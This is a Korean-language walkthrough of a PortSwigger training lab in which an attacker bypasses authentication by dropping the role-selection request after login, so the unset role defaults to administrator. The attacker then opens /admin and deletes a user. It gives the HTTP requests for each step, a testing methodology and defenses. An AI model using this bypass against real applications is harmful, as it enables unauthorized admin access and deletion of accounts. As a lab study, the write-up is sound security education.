# Lab: Authentication bypass via flawed state machine

## 개요

- **난이도**: Practitioner
- **주제**: Business Logic — 로그인 상태 머신 결함 / 역할 선택 단계 생략 / 기본 권한 상승
- **링크**: https://portswigger.net/web-security/logic-flaws/examples/lab-logic-flaws-authentication-bypass-via-flawed-state-machine

## 목표

로그인 과정의 상태 머신 결함을 이용해 **인증을 우회하고 관리자 권한을 얻은 뒤**,
`carlos` 계정을 삭제한다.

- 계정: `wiener:peter`
- 정상 흐름: `POST /login` → `GET /role-selector` → 홈
- 목표: role 선택 없이 `/admin` 접근 → `carlos` 삭제

## 배경 개념 — 상태 머신(State Machine) 결함

```
[정상 로그인 흐름]
  1) POST /login          : 자격증명 검증
  2) GET  /role-selector  : 사용할 역할 선택
  3) GET  /               : 선택한 역할로 홈 진입

[서버의 잘못된 가정]
  "로그인 후 사용자는 반드시 /role-selector 를 거친다."
  "역할이 선택되지 않았으면 이후 요청은 없을 것이다."

[실제 동작]
  POST /login 성공 후 세션은 생성되지만 역할은 아직 미설정 상태.
  /role-selector 를 건너뛰고 바로 /admin 또는 / 에 접근하면
  역할 미설정 상태가 "administrator" 로 처리된다.
  → 관리자 권한으로 인증 우회.
```

```
[핵심]
  상태 전이를 서버가 강제하지 않고,
  중간 단계를 건너뛰었을 때의 기본값을 안전하지 않게(admin) 잡았다.
```

## 취약 지점

```
[근본 원인]
  1) 로그인 후 역할 선택 단계의 완료 여부를 서버가 검증하지 않는다.
  2) 역할이 설정되지 않은 상태의 기본값이 최소 권한이 아니라 administrator 다.
  3) /admin 접근 시 세션의 역할 설정 상태를 확인하지 않는다.
  4) 상태 머신의 허용된 전이(login → role-selector → home)를 강제하지 않는다.
```

## 공격 단계

### 1단계 — 정상 로그인 흐름 관찰

`wiener:peter` 로 로그인하면 역할 선택 페이지로 리다이렉트된다.

```http
POST /login HTTP/1.1
Host: <lab-host>
Content-Type: application/x-www-form-urlencoded

csrf=<token>&username=wiener&password=peter
```

```
[응답]
  HTTP/1.1 302 Found
  Location: /role-selector
```

```
GET /role-selector HTTP/1.1
Host: <lab-host>
```

```
[관찰]
  역할 선택 전에는 홈/관리자 접근이 제한되는 것처럼 보인다.
  그러나 이는 role-selector 를 "정상적으로 거쳤을 때"의 동작일 뿐이다.
```

### 2단계 — 역할 선택 요청을 건너뛰기

Burp Proxy 로 로그인 과정을 보다가, `POST /login` 응답 후 이어지는
`GET /role-selector` 요청을 **Drop** 한다.

```
POST /login        → 302 /role-selector
GET /role-selector → Drop (서버로 보내지 않음)
```

```
[상태]
  세션은 이미 로그인된 상태
  역할(role)은 아직 선택되지 않은 상태
```

### 3단계 — 역할 선택 없이 관리자 페이지 접근

곧바로 홈 또는 `/admin` 으로 이동한다.

```http
GET /admin HTTP/1.1
Host: <lab-host>
Cookie: session=<session>
```

```
[결과]
  HTTP/1.1 200 OK
  관리자 패널 표시
  → 역할 미설정 상태가 administrator 로 처리되어 인증 우회 성공
```

### 4단계 — carlos 삭제

관리자 패널에서 `carlos` 삭제 링크를 호출한다.

```http
GET /admin/delete?username=carlos HTTP/1.1
Host: <lab-host>
Cookie: session=<session>
```

```
[정리]
  정상 로그인 흐름 관찰
    → POST /login 후 GET /role-selector 를 Drop
    → 역할 미설정 상태로 /admin 직접 접근
    → administrator 권한 획득 → carlos 삭제 → 랩 해결
```

## 상태 머신 테스트 방법론

```
[1] 전체 흐름의 단계 나열
  - 로그인 → 역할 선택/추가 인증 → 홈 → 관리자 기능
  - 각 단계의 요청, 응답, 세션 상태 변화를 기록.

[2] 단계 건너뛰기
  - 중간 요청을 Drop 하거나 직접 URL 로 이동.
  - 선행 단계 없이 최종 기능에 접근 가능한지 확인.

[3] 순서 뒤바꾸기 / 반복
  - 단계 순서를 바꾸거나 같은 단계를 여러 번 호출.
  - 이전/이후 상태에서 권한이 어떻게 달라지는지 확인.

[4] 미설정 상태의 기본값 확인
  - 역할/권한/플래그가 설정되지 않았을 때
    최소 권한으로 동작하는지, 아니면 관리자로 동작하는지 확인.

[5] 서버 측 상태 검증
  - 세션에 저장된 상태를 서버가 확인하는지.
  - 클라이언트가 보낸 role/step 파라미터를 신뢰하는지 확인.
```

## 방어

```
[근본 원칙]
  상태 전이는 서버가 강제하고, 미완료 상태의 기본 권한은 최소 권한이어야 한다.

[구체적 방어]
  1. 서버 측 상태 머신
     - 세션에 로그인/역할선택/인증완료 상태를 저장.
     - 허용된 전이만 처리하고, 중간 단계가 완료되지 않으면 접근 거부.
     - /admin 접근 시 "역할 선택 완료" 상태를 명시적으로 검사.

  2. 안전한 기본값
     - 역할 미설정 시 기본값을 administrator 가 아니라 "권한 없음"으로 설정.
     - 최소 권한 원칙(least privilege) 적용.
     - 역할은 서버 측 role 테이블에서 결정.

  3. 클라이언트 입력 불신
     - role, step, redirect 같은 파라미터를 권한 판단에 사용하지 않는다.
     - 상태는 오직 서버 세션/DB에서만 읽는다.

  4. 인증 흐름 완결성
     - 로그인 성공만으로 세션을 완전한 인증 상태로 만들지 않는다.
     - 모든 필수 단계(역할 선택, 2FA 등)를 마쳐야 인증 완료 플래그를 설정.
     - 미완료 세션은 민감 기능 접근 시 거부하고 로그인 흐름으로 되돌린다.

  5. 테스트와 모니터링
     - 단계 생략/순서 변경/직접 접근 시나리오를 회귀 테스트에 포함.
     - 비정상 상태 전이(역할 미설정 상태의 관리자 접근) 로깅/알림.
```

## 핵심 정리

- 로그인 후 역할 선택 단계(`/role-selector`)를 **Drop** 하고 `/admin` 으로 직접 접근하자 역할이 administrator 로 기본 설정되어 인증이 우회됐다.
- 본질은 **상태 머신의 중간 단계 완료 여부를 서버가 검증하지 않고, 미설정 상태의 기본값을 관리자로 둔 것**이다.
- 방어는 **서버 측 상태 전이 강제 + 안전한 기본 권한 + 역할을 서버에서 결정**하는 것이다.
- 로그인 성공만으로 인증이 완료됐다고 간주하지 말고, 필수 단계 완료를 명시적으로 확인해야 한다.

## 배운 점

- 로그인 흐름의 중간 단계도 보안 경계다. 건너뛰었을 때의 동작을 반드시 확인해야 한다.
- "설정되지 않음"의 기본값이 관리자 권한이면 그 자체가 취약점이다.
- 상태 머신은 UI 흐름이 아니라 서버 세션 상태로 강제해야 한다.
- 중간 요청 하나를 Drop 하는 것만으로 인증 우회가 가능할 수 있다.
